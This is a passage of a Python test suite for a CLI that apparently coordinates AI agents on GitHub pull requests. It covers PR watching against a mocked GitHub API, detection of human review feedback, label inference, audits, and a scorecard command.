        def _payload(self, endpoint: str) -> Any:
            if "/pulls?state=open" in endpoint:
                return [
                    {
                        "number": n,
                        "title": f"PR {n}",
                        "draft": p["draft"],
                        "head": {"sha": p["sha"]},
                    }
                    for n, p in sorted(self.pulls.items())
                ]
            for num, pr in self.pulls.items():
                if f"/commits/{pr['sha']}/check-runs" in endpoint:
                    return {"check_runs": pr["check_runs"]}
                if f"/commits/{pr['sha']}/status" in endpoint:
                    return {"state": "pending", "statuses": []}
                if f"/pulls/{num}/reviews" in endpoint:
                    return pr["reviews"]
                if f"/pulls/{num}/comments" in endpoint:
                    return list(reversed(pr["inline"]))
                if f"/issues/{num}/comments" in endpoint:
                    return list(reversed(pr["comments"]))
            return []

        def get(
            self, gh_cli: str, endpoint: str, *, host: str = "github.com", etag: str = ""
        ) -> tuple[int, str, Any]:
            data = self._payload(endpoint)
            tag = '"' + str(abs(hash(json.dumps(data, sort_keys=True)))) + '"'
            if etag and etag == tag:
                self.calls.append((endpoint, 304))
                return 304, etag, None
            self.calls.append((endpoint, 200))
            return 200, tag, data

    def _watch(
        self,
        root: Path,
        server: Any,
        *args: str,
        start: float = 1_800_000_000.0,
        on_sleep: Any = None,
        rows: list[dict[str, Any]] | None = None,
    ) -> tuple[dict[str, Any], dict[str, Any]]:
        clock = {"now": start, "sleeps": 0, "enrich_calls": 0}

        def fake_sleep(seconds: float) -> None:
            clock["now"] += float(seconds)
            clock["sleeps"] += 1
            if on_sleep is not None:
                on_sleep(clock)

        def fake_rows(*_a: Any, **_kw: Any) -> list[dict[str, Any]]:
            clock["enrich_calls"] += 1
            return list(rows or [])

        buf = io.StringIO()
        with (
            mock.patch.object(self.cli, "_watch_rest_get", side_effect=server.get),
            mock.patch.object(self.cli, "_watch_sleep", side_effect=fake_sleep),
            mock.patch.object(self.cli, "_watch_clock", side_effect=lambda: clock["now"]),
            mock.patch.object(self.cli, "_compute_pr_rows", side_effect=fake_rows),
            mock.patch.object(self.cli, "_git_fetch_origin", return_value=None),
            mock.patch.object(
                self.cli, "gql", side_effect=AssertionError("watch must not use GraphQL")
            ),
            mock.patch.object(
                self.cli,
                "gh_rest_json",
                side_effect=AssertionError("watch polls via _watch_rest_get"),
            ),
            redirect_stdout(buf),
        ):
            rc = self.cli.main(["--repo-dir", str(root), "watch", "--json", *args])
        self.assertEqual(rc, 0)
        return json.loads(buf.getvalue()), clock

    def test_watch_idle_uses_only_conditional_rest_and_times_out(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            server = self._FakeGitHub()
            server.add_pr(101, "a" * 40)
            out, clock = self._watch(root, server, "--interval", "30", "--max-wait", "90")
            self.assertEqual(out["reason"], "timeout")
            self.assertEqual(out["changes"], [])
            self.assertEqual(out["polls"], 4)
            self.assertEqual(clock["sleeps"], 3)
            # Idle costs no enrichment (and so no GraphQL): only REST polls.
            self.assertEqual(clock["enrich_calls"], 0)
            # First poll downloads 6 endpoints; every later poll is answered 304 Not Modified.
            fresh = [c for c in server.calls if c[1] == 200]
            unchanged = [c for c in server.calls if c[1] == 304]
            self.assertEqual(len(fresh), 6)
            self.assertEqual(len(unchanged), 18)
            state = json.loads(
                (root / ".agents" / "coordinator" / "runtime" / "watch_state.json").read_text()
            )
            self.assertEqual(state["prs"]["101"]["head_oid"], "a" * 40)
            self.assertTrue(state["prs"]["101"]["is_draft"])

    def test_watch_wakes_at_once_on_a_late_bot_inline_comment(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            server = self._FakeGitHub()
            server.add_pr(101, "a" * 40, draft=False)

            def bot_comments_after_second_sleep(clock: dict[str, Any]) -> None:
                if clock["sleeps"] == 2:
                    server.pulls[101]["inline"].append(
                        {"id": 7001, "user": {"login": "review-bot"}}
                    )

            rows = [self._row(is_draft=False, next_action="UNRESOLVED_BOT_THREADS")]
            out, clock = self._watch(
                root,
                server,
                "--interval",
                "30",
                "--max-wait",
                "1800",
                on_sleep=bot_comments_after_second_sleep,
                rows=rows,
            )
            self.assertEqual(out["reason"], "changed")
            self.assertEqual([c["kind"] for c in out["changes"]], ["inline_comment"])
            self.assertEqual(out["changes"][0]["pr"], 101)
            self.assertEqual(clock["sleeps"], 2, "woke on the first poll after the comment")
            self.assertEqual(out["waited_seconds"], 60)
            self.assertEqual(clock["enrich_calls"], 1, "one enrichment per wake-up")
            self.assertEqual(
                out["actionable_prs"],
                [
                    {
                        "number": 101,
                        "next_action": "UNRESOLVED_BOT_THREADS",
                        "head_oid": rows[0]["head_oid"],
                    }
                ],
            )
            self.assertEqual(out["prs"][0]["next_action"], "UNRESOLVED_BOT_THREADS")
            self.assertEqual(out["prs"][0]["unresolved_bot_threads"], 0)

    def test_watch_wakes_once_when_the_settle_window_ends(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            start = 1_800_000_000.0

            def iso(ts: float) -> str:
                return datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

            server = self._FakeGitHub()
            server.add_pr(101, "a" * 40, draft=False)
            # CI finished 20 minutes ago while the PR was a Draft; it was promoted 100s ago.
            server.pulls[101]["check_runs"] = [
                {"status": "completed", "conclusion": "success", "completed_at": iso(start - 1200)}
            ]
            self._write_takeover(root, 101, iso(start - 100))
            rows = [self._row(is_draft=False, next_action="WAITING_HUMAN_REVIEW")]
            out, clock = self._watch(
                root, server, "--interval", "60", "--max-wait", "1800", start=start, rows=rows
            )
            self.assertEqual(out["reason"], "changed")
            self.assertEqual([c["kind"] for c in out["changes"]], ["settle_expired"])
            # The window is 300s from the ready flip, so it ends 200s in: the 4th poll (240s).
            self.assertEqual(out["waited_seconds"], 240)
            self.assertEqual(clock["enrich_calls"], 1)
            state_path = root / ".agents" / "coordinator" / "runtime" / "watch_state.json"
            self.assertEqual(
                json.loads(state_path.read_text())["prs"]["101"]["settle_expires_at"],
                iso(start + 200),
            )
            # The same window does not wake the Coordinator a second time.
            again, clock2 = self._watch(
                root, server, "--interval", "60", "--max-wait", "120", start=start + 300, rows=rows
            )
            self.assertEqual(again["reason"], "timeout")
            self.assertEqual(clock2["enrich_calls"], 0)

    def test_watch_restart_reports_changes_made_while_it_was_not_running(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            server = self._FakeGitHub()
            server.add_pr(101, "a" * 40)
            first, _ = self._watch(root, server, "--once")
            self.assertEqual(first["reason"], "no_change")

            # While the Coordinator is busy: a new commit, a review, CI finishing, a ready
            # flip, and a second PR.
            pr = server.pulls[101]
            pr["sha"] = "b" * 40
            pr["draft"] = False
            pr["reviews"].append({"id": 5, "state": "CHANGES_REQUESTED"})
            pr["check_runs"] = [
                {
                    "status": "completed",
                    "conclusion": "failure",
                    "completed_at": "2026-11-07T12:00:00Z",
                }
            ]
            server.add_pr(102, "c" * 40)
            rows = [
                self._row(is_draft=False, head_oid="b" * 40, next_action="FAILING_CI (unit-tests)"),
                self._row(number=102, head_oid="c" * 40),
            ]
            out, clock = self._watch(root, server, "--max-wait", "600", rows=rows)
            self.assertEqual(out["reason"], "changed")
            self.assertEqual(clock["sleeps"], 0, "reported on the very first poll after restart")
            kinds = {(c["pr"], c["kind"]) for c in out["changes"]}
            self.assertEqual(
                kinds,
                {
                    (101, "head_changed"),
                    (101, "draft_to_ready"),
                    (101, "checks_failed"),
                    (101, "review"),
                    (102, "pr_opened"),
                },
            )
            self.assertEqual([a["number"] for a in out["actionable_prs"]], [101])
            # --pr limits the watch to the PRs named.
            pr["comments"].append({"id": 900})
            server.pulls[102]["comments"].append({"id": 901})
            only, _ = self._watch(root, server, "--once", "--pr", "102", rows=rows)
            self.assertEqual({c["pr"] for c in only["changes"]}, {102})

    def test_watch_reports_closed_prs_then_no_open_prs(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            server = self._FakeGitHub()
            empty, clock = self._watch(root, server, "--max-wait", "600")
            self.assertEqual(empty["reason"], "no_open_prs")
            self.assertEqual((clock["sleeps"], clock["enrich_calls"]), (0, 0))

            server.add_pr(101, "a" * 40)
            opened, _ = self._watch(root, server, "--once", rows=[self._row()])
            self.assertEqual([c["kind"] for c in opened["changes"]], ["pr_opened"])
            del server.pulls[101]
            closed, _ = self._watch(root, server, "--max-wait", "600")
            self.assertEqual(closed["reason"], "changed")
            self.assertEqual(
                [(c["pr"], c["kind"]) for c in closed["changes"]], [(101, "pr_closed")]
            )
            done, _ = self._watch(root, server, "--max-wait", "600")
            self.assertEqual(done["reason"], "no_open_prs")

            # A custom --state-file keeps its own snapshot.
            custom = Path(tmp) / "custom_watch.json"
            server.add_pr(103, "d" * 40)
            base, _ = self._watch(root, server, "--once", "--state-file", str(custom))
            self.assertEqual(base["reason"], "no_change")
            self.assertEqual(base["state_file"], str(custom.resolve()))
            self.assertIn("103", json.loads(custom.read_text())["prs"])

    # ----- v0.3.12: Scorecard support -----

    def _comment(self, login: str, at: str, body: str, cid: int = 1) -> dict[str, Any]:
        return {"databaseId": cid, "author": {"login": login}, "createdAt": at, "body": body}

    def test_solo_owner_comment_followed_by_commit_is_recorded_as_human_escape(self) -> None:
        """An owner cannot request changes on their own PR; a review plus a fix commit counts.

        Workers post plain comments under the owner's login, so only the owner's review
        (or the comment that opens an inline thread) is read as the owner's feedback.
        """
        lgtm = self._comment(
            "leaddev",
            "2026-11-07T12:05:00Z",
            "### Adversarial Review — Round 1 (`1111111`) — LGTM\n\nVerified all checks.",
            10,
        )
        owner_note = self._comment(
            "leaddev", "2026-11-07T12:20:00Z", "The empty state copy is wrong on small screens.", 11
        )
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp, {"owner_login": "leaddev", "bot_logins": ["review-bot"]})
            self._write_takeover(root, 101, "2026-11-07T12:10:00Z")
            escapes = root / ".agents" / "coordinator" / "runtime" / "human_escapes.jsonl"

            # 1. Owner comment after the Ready flip, no later commit, no action wording: nothing.
            node = self._pr_node(
                draft=False, committed="2026-11-07T12:00:00Z", ci_done="2026-11-07T12:02:00Z"
            )
            node["comments"] = {"nodes": [lgtm, owner_note]}
            row = self._run_prs(root, node, "2026-11-07T12:25:00Z")
            self.assertFalse(row["human_escape"])
            self.assertFalse(row["human_escape_auto"]["detected"])
            self.assertFalse(escapes.exists())

            # 2. A fix commit lands after the plain comment: still nothing, because a plain
            # comment under the shared login may be a worker's.
            fixed = self._pr_node(
                draft=False, committed="2026-11-07T12:30:00Z", ci_done="2026-11-07T12:32:00Z"
            )
            fixed["comments"] = {"nodes": [lgtm, owner_note]}
            row = self._run_prs(root, fixed, "2026-11-07T12:39:00Z")
            self.assertFalse(row["human_escape"])
            self.assertFalse(escapes.exists())

            # The same words sent as a review: recorded once as a human escape.
            fixed["comments"] = {"nodes": [lgtm]}
            fixed["reviews"] = {
                "nodes": [
                    {
                        "author": {"login": "leaddev"},
                        "state": "COMMENTED",
                        "submittedAt": "2026-11-07T12:20:00Z",
                        "body": "The empty state copy is wrong on small screens.",
                    }
                ]
            }
            row = self._run_prs(root, fixed, "2026-11-07T12:40:00Z")
            self.assertTrue(row["human_escape"])
            self.assertEqual(row["human_escape_reviewers"], ["leaddev"])
            self.assertEqual(row["human_escape_auto"]["detection"], "comment_then_commit")
            self.assertTrue(row["human_escape_auto"]["recorded_now"])
            recorded = [json.loads(ln) for ln in escapes.read_text().splitlines() if ln.strip()]
            self.assertEqual(len(recorded), 1)
            self.assertEqual(recorded[0]["pr"], 101)
            self.assertEqual(recorded[0]["issue"], 21)
            self.assertTrue(recorded[0]["auto_detected"])
            self.assertFalse(recorded[0]["distilled"])
            self.assertEqual(recorded[0]["human_reviewers"], ["leaddev"])
            self.assertIn("empty state copy", recorded[0]["reviewer_comments"][0]["body"])
            self.assertEqual(recorded[0]["area"], "inferred:server")

            # 3. Polling again changes nothing (idempotent).
            before = escapes.read_text()
            again = self._run_prs(root, fixed, "2026-11-07T12:41:00Z")
            self.assertTrue(again["human_escape"])
            self.assertFalse(again["human_escape_auto"]["recorded_now"])
            self.assertEqual(escapes.read_text(), before)

        detect = self.cli.detect_post_ready_human_feedback
        ready = datetime(2026, 11, 7, 12, 10, tzinfo=timezone.utc)
        head = datetime(2026, 11, 7, 12, 30, tzinfo=timezone.utc)

        def run(comments: list[dict[str, Any]], **over: Any) -> dict[str, Any]:
            kwargs: dict[str, Any] = {
                "author_login": "leaddev",
                "owner_login": "leaddev",
                "bot_logins": {"review-bot"},
                "ready_at": ready,
                "head_committed_at": head,
                "head_is_merge_sync": False,
                # Workers have a login of their own here, so the owner's comments count.
                "workers_share_owner_login": False,
            }
            kwargs.update(over)
            return detect({"comments": {"nodes": comments}}, **kwargs)

        self.assertTrue(run([owner_note])["detected"])
        # By default the author's login is shared with workers: a plain comment is not feedback.
        self.assertFalse(run([owner_note], workers_share_owner_login=None)["detected"])
        # Agent-written comments posted under the owner's token are not human feedback.
        for marker in (
            "ORIGIN: CODE_BUG — fixed the rounding",
            "### Fix Round 2\nPushed a fix.",
            "### Test Review — Round 1",
            "### Bot PR Assessment (`abc1234`) — LGTM",
        ):
            agent = self._comment("leaddev", "2026-11-07T12:20:00Z", marker)
            self.assertFalse(run([agent])["detected"], marker)
        # Comments before the Ready flip, from bots, or from a non-owner author do not count.
        early = self._comment("leaddev", "2026-11-07T12:01:00Z", "Looks odd on mobile.")
        self.assertFalse(run([early])["detected"])
        bot = self._comment("review-bot", "2026-11-07T12:20:00Z", "Possible null dereference.")
        self.assertFalse(run([bot])["detected"])
        self.assertFalse(run([owner_note], owner_login="someone-else")["detected"])
        self.assertFalse(run([owner_note], ready_at=None)["detected"])
        # A merge of the base branch is not a fix. Clear action wording with no commit
        # after it is a pending request, not yet an escape: it has led to no work so far.
        self.assertFalse(run([owner_note], head_is_merge_sync=True)["detected"])
        ask = self._comment("leaddev", "2026-11-07T12:20:00Z", "This needs an update before merge.")
        asked = run([ask], head_committed_at=datetime(2026, 11, 7, 12, 0, tzinfo=timezone.utc))
        self.assertEqual((asked["detected"], asked["pending_request"]), (False, True))
        # Another person's plain "COMMENTED" review followed by a fix counts too.
        review = {
            "reviews": {
                "nodes": [
                    {
                        "authorAssociation": "COLLABORATOR",
                        "author": {"login": "alice"},
                        "state": "COMMENTED",
                        "submittedAt": "2026-11-07T12:22:00Z",
                        "body": "Totals are off by one cent for split refunds.",
                    }
                ]
            }
        }
        res = detect(
            review,
            author_login="leaddev",
            owner_login="leaddev",
            bot_logins=set(),
            ready_at=ready,
            head_committed_at=head,
            head_is_merge_sync=False,
        )
        self.assertEqual(res["reviewers"], ["alice"])

    def test_gate2_transitions_accept_test_review_origins(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            base = ["--repo-dir", str(root), "transition", "--issue", "21", "--json"]

            def run(*extra: str) -> dict[str, Any]:
                buf = io.StringIO()
                with redirect_stdout(buf):
                    self.assertEqual(self.cli.main([*base, *extra]), 0)
                return json.loads(buf.getvalue())

            for origin in self.cli.GATE2_ORIGIN_BUCKETS:
                rec = run(
                    "--event", "TESTS_CHANGES_NEEDED", "--origin", origin, "--round", "1",
                    "--reason", "Mock skips the currency column",
                )  # fmt: skip
                # A kind of test gap given as the cause is filed as the test category.
                self.assertEqual((rec["origin"], rec["test_category"]), ("WEAK_TESTS", origin))
                self.assertEqual(rec["reason"], "Mock skips the currency column")
            self.assertEqual(
                self.cli.GATE2_ORIGIN_BUCKETS,
                ("MOCK_DRIFT", "MISSING_AC", "WEAK_ASSERTION", "ASYMMETRY", "RACE_CLOCK"),
            )
            # The five bounce origins still work on Gate 2 and everywhere else.
            self.assertEqual(
                run(
                    "--event",
                    "TESTS_CHANGES_NEEDED",
                    "--origin",
                    "WEAK_TESTS",
                    "--round",
                    "1",
                    "--reason",
                    "Mock skips the currency column",
                )["origin"],  # fmt: skip
                "WEAK_TESTS",
            )
            self.assertEqual(
                run(
                    "--event",
                    "ADV_CHANGES_NEEDED",
                    "--origin",
                    "CODE_BUG",
                    "--round",
                    "1",
                    "--reason",
                    "Mock skips the currency column",
                )["origin"],  # fmt: skip
                "CODE_BUG",
            )
            # Gate 2 origins are refused on other events, and unknown origins everywhere.
            for bad in (
                ("--event", "ADV_CHANGES_NEEDED", "--origin", "MOCK_DRIFT"),
                ("--event", "TESTS_CHANGES_NEEDED", "--origin", "NOT_AN_ORIGIN"),
            ):
                with self.assertRaises(SystemExit), redirect_stdout(io.StringIO()):
                    self.cli.main([*base, *bad])

    def test_area_inference_and_label_areas_command(self) -> None:
        infer = self.cli.infer_area_slug
        self.assertEqual(infer(["docs/guide.md", "README.md"]), "docs")
        self.assertEqual(
            infer(["web/src/App.tsx", "web/src/app.css", "tests/test_app.py"]), "frontend"
        )
        self.assertEqual(infer(["server/api/routes.py", "tests/test_routes.py"]), "server")
        self.assertEqual(infer(["ios/App/Main.swift"]), "mobile")
        self.assertEqual(infer([".github/workflows/ci.yml", "terraform/main.tf"]), "infra")
        self.assertEqual(infer(["tests/test_only.py"]), "server")
        self.assertEqual(infer(["tests/fixtures/data.bin"]), "tests")
        self.assertEqual(infer(["./.github/workflows/ci.yml"]), "infra")
        self.assertEqual(infer([], "Add dark theme toggle to settings page"), "frontend")
        self.assertEqual(infer([], "Rotate API keys on the server"), "server")
        self.assertEqual(infer([], "Misc"), "")

        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            (root / "web").mkdir()
            (root / "web" / "App.tsx").write_text("x\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(root), "add", "."], check=True, capture_output=True)

            def issue(number: int, title: str, body: str, labels: list[str]) -> dict[str, Any]:
                return {
                    "number": number,
                    "title": title,
                    "body": body,
                    "labels": [{"name": name} for name in labels],
                }

            issues = [
                issue(1, "Session list polish", "Edit web/App.tsx.", []),
                issue(2, "Document the sync protocol", "Extend docs/sync.md.", ["documentation"]),
                issue(3, "Rotate API keys on the server", "", []),
                issue(4, "Already labeled", "", ["area:billing"]),
                issue(5, "Misc", "", []),
                {**issue(6, "A pull request", "", []), "pull_request": {"url": "x"}},
            ]

            def fake_rest(gh_cli: str, endpoint: str, *, host: str = "github.com") -> Any:
                return issues if "page=1" in endpoint else []

            def run(*args: str) -> tuple[dict[str, Any], list[list[str]]]:
                gh_calls: list[list[str]] = []

                def fake_gh(gh_cli: str, gh_args: list[str], **_kw: Any) -> str:
                    gh_calls.append(list(gh_args))
                    return ""

                buf = io.StringIO()
                with (
                    mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest),
                    mock.patch.object(self.cli, "run_gh_cli", side_effect=fake_gh),
                    redirect_stdout(buf),
                ):
                    rc = self.cli.main(["--repo-dir", str(root), "label-areas", "--json", *args])
                self.assertEqual(rc, 0)
                return json.loads(buf.getvalue()), gh_calls

            out, gh_calls = run()
            self.assertEqual(
                (out["open_issues"], out["already_labeled"], out["unlabeled"]), (5, 1, 4)
            )
            self.assertEqual(out["unlabeled_pct"], 80)
            proposed = {p["number"]: p["proposed_label"] for p in out["proposals"]}
            self.assertEqual(
                proposed, {1: "area:frontend", 2: "area:docs", 3: "area:server", 5: None}
            )
            self.assertEqual(gh_calls, [], "a proposal run changes nothing")

            out, gh_calls = run("--apply")
            self.assertEqual(out["applied"], [1, 2, 3])
            created = [c[2] for c in gh_calls if c[:2] == ["label", "create"]]
            self.assertEqual(created, ["area:docs", "area:frontend", "area:server"])
            edits = [c for c in gh_calls if c[:2] == ["issue", "edit"]]
            self.assertEqual(
                edits[0],
                ["issue", "edit", "1", "-R", "acme-org/widget-api", "--add-label", "area:frontend"],
            )

        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp, {"dry_run": True})
            buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "gh_rest_json", return_value=[]),
                mock.patch.object(self.cli, "run_gh_cli", side_effect=AssertionError("dry run")),
                redirect_stdout(buf),
            ):
                self.cli.main(["--repo-dir", str(root), "label-areas", "--apply", "--json"])
            self.assertEqual(json.loads(buf.getvalue())["apply_skipped_reason"], "dry_run is on")

    def test_pitfalls_audit_reports_budget_and_untagged_bullets(self) -> None:
        audit = self.cli.audit_pitfalls_markdown
        healthy = audit(
            "# Pitfalls\n\n## [area:billing] Billing\n- Round half up.\n- Check currency.\n\n"
            "## Global guardrails\n- Never commit secrets.\n\n"
            "## Notes\n- A one-off story.\n- [area:auth] Token rotation needs a test.\n"
        )
        self.assertEqual(healthy["bulletCount"], 5)
        self.assertEqual(healthy["untaggedBullets"], 1)
        self.assertEqual(
            healthy["byAreaCounts"], {"billing": 2, "auth": 1, "global": 1, "untagged": 1}
        )
        self.assertEqual(healthy["status"], "healthy")
        self.assertEqual((healthy["maxBullets"], healthy["maxBytes"]), (35, 12 * 1024))

        many = "## [area:billing] Billing\n" + "".join(f"- Rule {i}.\n" for i in range(36))
        self.assertEqual(audit(many)["status"], "bloated")
        self.assertEqual(audit(many)["bulletCount"], 36)
        big = "## [area:billing] Billing\n- " + ("x" * (12 * 1024 + 10)) + "\n"
        self.assertEqual(audit(big)["status"], "bloated")
        self.assertEqual(audit("")["status"], "healthy")

        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            (root / ".agents" / "coordinator" / "review-pitfalls.md").write_text(
                many, encoding="utf-8"
            )
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = self.cli.main(["--repo-dir", str(root), "pitfalls", "--audit", "--json"])
            out = json.loads(buf.getvalue())
            self.assertEqual(rc, 0)
            self.assertEqual(
                (out["exists"], out["bulletCount"], out["status"]), (True, 36, "bloated")
            )
            self.assertEqual(out["byAreaCounts"], {"billing": 36})

    def test_audit_ci_parity_finds_tests_skipped_by_scoped_gates(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cfg = {
                "scoped_gates": {
                    "docs/**": "python3 scripts/check_docs.py",
                    "dashboard/frontend/**": "npm --prefix dashboard/frontend test",
                }
            }
            root = self._repo(tmp, cfg)
            files = {
                "docs/research/note.md": "x\n",
                "dashboard/frontend/src/App.tsx": "x\n",
                "dashboard/frontend/src/App.test.tsx": "import './App';\n",
                "tests/test_docs_contract.py": (
                    "from pathlib import Path\nROOT = Path(__file__).parents[1]\n"
                    'NOTE = ROOT / "docs" / "research" / "note.md"\n'
                ),
                "tests/test_frontend_manifest.py": (
                    'import os\nMANIFEST = os.path.join("dashboard", "frontend", "package.json")\n'
                ),
                "tests/test_literal.py": 'TARGET = "docs/research/note.md"\n',
                "tests/test_unrelated.py": (
                    'NAME = "docstring helper"\nPATH = "src/docs_helper.py"\n'
                ),
            }
            for rel, text in files.items():
                path = root / rel
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_text(text, encoding="utf-8")
            subprocess.run(["git", "-C", str(root), "add", "."], check=True, capture_output=True)

            spots = self.cli.find_scoped_gate_blind_spots(root, cfg)
            found = sorted((s["pattern"], s["test_file"]) for s in spots)
            self.assertEqual(
                found,
                [
                    ("dashboard/frontend/**", "tests/test_frontend_manifest.py"),
                    ("docs/**", "tests/test_docs_contract.py"),
                    ("docs/**", "tests/test_literal.py"),
                ],
            )
            self.assertIn("tests/test_docs_contract.py", spots[0]["fix"] + spots[1]["fix"])

            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = self.cli.main(["--repo-dir", str(root), "audit-ci-parity", "--json"])
            out = json.loads(buf.getvalue())
            self.assertEqual(rc, 1)
            self.assertFalse(out["passed"])
            self.assertEqual(len(out["scoped_gate_blind_spots"]), 3)

            # Once the scoped commands run those tests, the audit is clean.
            fixed = {
                "scoped_gates": {
                    "docs/**": "python3 scripts/check_docs.py && python3 -m pytest "
                    "tests/test_docs_contract.py tests/test_literal.py",
                    "dashboard/frontend/**": "npm --prefix dashboard/frontend test && "
                    "python3 -m pytest tests/",
                }
            }
            self.assertEqual(self.cli.find_scoped_gate_blind_spots(root, fixed), [])
            self.assertEqual(self.cli.find_scoped_gate_blind_spots(root, {}), [])

    def test_scorecard_command_matches_the_board_calculation(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp, {"scoped_gates": {"docs/**": "python3 scripts/check_docs.py"}})
            (root / ".agents" / "coordinator" / "review-pitfalls.md").write_text(
                "## [area:billing] Billing\n" + "".join(f"- Rule {i}.\n" for i in range(40)),
                encoding="utf-8",
            )
            ledger = Path(tmp) / "ledger.jsonl"
            rows = []
            for idx, issue in enumerate((31, 32, 33, 34, 35)):
                rows.append(
                    {
                        "key": f"acme-org/widget-api#{issue}",
                        "repoSlug": "acme-org/widget-api",
                        "issue": issue,
                        "title": f"Ticket {issue}",
                        "area": "area:billing",
                        "gate": 6,
                        "merged": True,
                        "prNumber": 500 + issue,
                        "testRounds": 1 if idx < 3 else 0,
                        "advRounds": 1,
                        "bounceCycles": 0,
                        "bounceOrigins": [],
                        "humanEscape": False,
                        "changedFiles": ["server/billing.py"],
                        "updatedAtMs": 1_800_000_000_000 + idx,
                    }
                )
            ledger.write_text("".join(json.dumps(r) + "\n" for r in rows), encoding="utf-8")
            argv = ["--repo-dir", str(root), "scorecard", "--ledger-file", str(ledger)]
            # The command runs the board as a child process. Give that process a temporary
            # home and data folder so that it never touches the real ones.
            (Path(tmp) / "home").mkdir()
            child_env = mock.patch.dict(
                os.environ,
                {
                    "HOME": str(Path(tmp) / "home"),
                    "ANTIGRAVITY_EXECUTABLE_DATA_DIR": str(Path(tmp) / "board-data"),
                },
            )
            child_env.start()
            self.addCleanup(child_env.stop)

            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = self.cli.main([*argv, "--json"])
            self.assertEqual(rc, 0)
            card = json.loads(buf.getvalue())
            self.assertEqual(card["repo"]["repoSlug"], "acme-org/widget-api")
            self.assertEqual(card["window"], "all")
            self.assertEqual(card["kpis"]["trackedTickets"], 5)
            self.assertEqual(card["kpis"]["gate2CleanPct"], 40)
            self.assertTrue(card["gate2Churn"]["detected"])
            self.assertEqual(card["pitfallHealth"]["status"], "bloated")
            self.assertEqual(card["pitfallHealth"]["bulletCount"], 40)
            titles = [b["title"] for b in card["operatorBrief"]]
            self.assertIn(
                "Do NOT add more prose to review-pitfalls.md until it is compacted", titles
            )
            self.assertTrue(any("Gate 2" in t for t in titles))
            for item in card["operatorBrief"]:
                for field in ("tierLabel", "evidence", "action", "impact", "risk"):
                    self.assertTrue(item[field], field)

            text = io.StringIO()
            with redirect_stdout(text):
                self.assertEqual(self.cli.main([*argv, "--window", "last20"]), 0)
            self.assertIn("Scorecard (last20, 5 tickets)", text.getvalue())
            self.assertIn("Pitfalls file: 40 bullets", text.getvalue())
            self.assertIn("Why not the alternative:", text.getvalue())

            # Without Node.js the command says so and exits non-zero.
            err = io.StringIO()
            with (
                mock.patch.object(self.cli.shutil, "which", return_value=None),
                redirect_stdout(err),
            ):
                self.assertEqual(self.cli.main([*argv, "--json"]), 2)
            self.assertIn("Node.js", json.loads(err.getvalue())["error"])

    def _scorecard_child_env(self, tmp: str) -> None:
        """Give the board child process a temporary home and host data folder."""
        (Path(tmp) / "home").mkdir(exist_ok=True)
        child_env = mock.patch.dict(
            os.environ,
            {
                "HOME": str(Path(tmp) / "home"),
                "ANTIGRAVITY_EXECUTABLE_DATA_DIR": str(Path(tmp) / "board-data"),
            },
        )
        child_env.start()
        self.addCleanup(child_env.stop)

    def _big_ledger(self, tmp: str, count: int = 400) -> Path:
        origins = ("CODE_BUG", "WEAK_TESTS", "SPEC_GAP")
        rows = []
        for i in range(1, count + 1):
            rows.append(
                {
                    "key": f"acme-org/widget-api#{i}",
                    "repoSlug": "acme-org/widget-api",
                    "issue": i,
                    "title": f"Ticket {i} adds a thing",
                    "area": f"area:zone{i % 25}",
                    "gate": 6,
                    "merged": True,
                    "prNumber": 1000 + i,
                    "testRounds": i % 3,
                    "advRounds": 1 + i % 4,
                    "bounceCycles": i % 2,
                    "bounceOrigins": [origins[i % 3]],
                    "humanEscape": i % 7 == 0,
                    "changedFiles": [f"server/zone{i % 25}/handler.py"],
                    "updatedAtMs": 1_800_000_000_000 + i,
                }
            )
        ledger = Path(tmp) / "ledger.jsonl"
        ledger.write_text("".join(json.dumps(r) + "\n" for r in rows), encoding="utf-8")
        return ledger

    def test_scorecard_answer_is_complete_for_a_large_project(self) -> None:
        # The full answer for 400 tickets is over 64 KiB. The board used to exit before a
        # pipe that size had drained, so the command failed with "did not return JSON".
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp, {})
            ledger = self._big_ledger(tmp)
            self._scorecard_child_env(tmp)
            argv = ["--repo-dir", str(root), "scorecard", "--ledger-file", str(ledger), "--json"]

            buf = io.StringIO()
            with redirect_stdout(buf):
                self.assertEqual(self.cli.main(argv), 0)
            summary = json.loads(buf.getvalue())
            self.assertEqual(summary["kpis"]["trackedTickets"], 400)
            self.assertEqual(summary["detail"], "summary")
            self.assertEqual(len(summary["byArea"]), 10)
            self.assertEqual(summary["omitted"]["byArea"], 15)
            self.assertEqual(summary["dataWarnings"], [])

            buf = io.StringIO()
            with redirect_stdout(buf):
                self.assertEqual(self.cli.main([*argv, "--full"]), 0)
            self.assertGreater(len(buf.getvalue()), 65536)
            full = json.loads(buf.getvalue())
            self.assertEqual(full["detail"], "full")
            self.assertEqual(len(full["byArea"]), 25)
            self.assertEqual(full["kpis"], summary["kpis"])
            self.assertNotIn("omitted", full)

    def test_scorecard_prints_runtime_files_that_could_not_be_read(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp, {})
            runtime = root / ".agents" / "coordinator" / "runtime"
            runtime.mkdir(parents=True, exist_ok=True)
            # A folder where a runtime file should be: every read of it fails.
            (runtime / "human_escapes.jsonl").mkdir()
            (runtime / "human_escapes.jsonl" / "x").write_text("x", encoding="utf-8")
